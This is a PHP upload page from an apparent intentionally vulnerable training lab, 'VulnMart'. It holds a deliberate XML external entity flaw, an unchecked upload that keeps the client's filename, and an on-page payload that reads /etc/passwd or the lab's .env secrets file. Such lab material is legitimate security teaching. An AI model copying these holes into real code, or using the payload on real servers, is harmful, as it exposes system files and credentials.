<?php
require_once __DIR__ . '/includes/session.php';
$msg = '';
$parsed = '';

if ($_SERVER['REQUEST_METHOD'] === 'POST' && isset($_FILES['avatar']) && $_FILES['avatar']['tmp_name']) {
    $tmp = $_FILES['avatar']['tmp_name'];
    $name = basename($_FILES['avatar']['name']);
    $dest = __DIR__ . '/uploads/' . $name;
    move_uploaded_file($tmp, $dest);

    // VULNERABLE: XXE - the file is parsed as XML/SVG without disabling
    // external entity resolution. On PHP < 8.0 (common on older XAMPP
    // installs) this lets an uploaded .svg read local files on the server
    // via <!ENTITY xxe SYSTEM "file:///etc/passwd"> style payloads.
    // NOTE: PHP 8.0+ disables external entity loading by default, so this
    // exact payload may not pop on newer PHP - still worth documenting as
    // a finding if you're on an older interpreter (check `php -v`).
    if (function_exists('libxml_disable_entity_loader')) {
        @libxml_disable_entity_loader(false);
    }
    libxml_use_internal_errors(true);
    $xml = simplexml_load_file($dest, 'SimpleXMLElement', LIBXML_NOENT);
    if ($xml !== false) {
        $parsed = htmlspecialchars((string)$xml->asXML());
    } else {
        $parsed = "(could not parse as XML/SVG, or external entities are disabled on this PHP version)";
    }
    $msg = "Uploaded to uploads/" . htmlspecialchars($name);
}
?>
<!DOCTYPE html>
<html><head><meta charset="UTF-8"><title>Upload Avatar - VulnMart</title><link rel="stylesheet" href="assets/style.css"></head>
<body>
<h2>Upload Profile Picture (SVG/XML accepted)</h2>
<form method="POST" enctype="multipart/form-data">
  <input type="file" name="avatar">
  <button type="submit">Upload</button>
</form>
<?php if ($msg): ?><p><?= $msg ?></p><pre><?= $parsed ?></pre><?php endif; ?>
<p class="hint">💡 Create <code>xxe.svg</code> with:</p>
<pre>&lt;?xml version="1.0" standalone="yes"?&gt;
&lt;!DOCTYPE svg [ &lt;!ENTITY xxe SYSTEM "file:///etc/passwd" &gt; ]&gt;
&lt;svg width="100" height="100"&gt;&lt;text&gt;&amp;xxe;&lt;/text&gt;&lt;/svg&gt;</pre>
<p>On Windows/XAMPP try <code>file:///C:/xampp/htdocs/VulnMart-PracticeLab/.env</code> instead.</p>
<a href="index.php">Back</a>
</body></html>
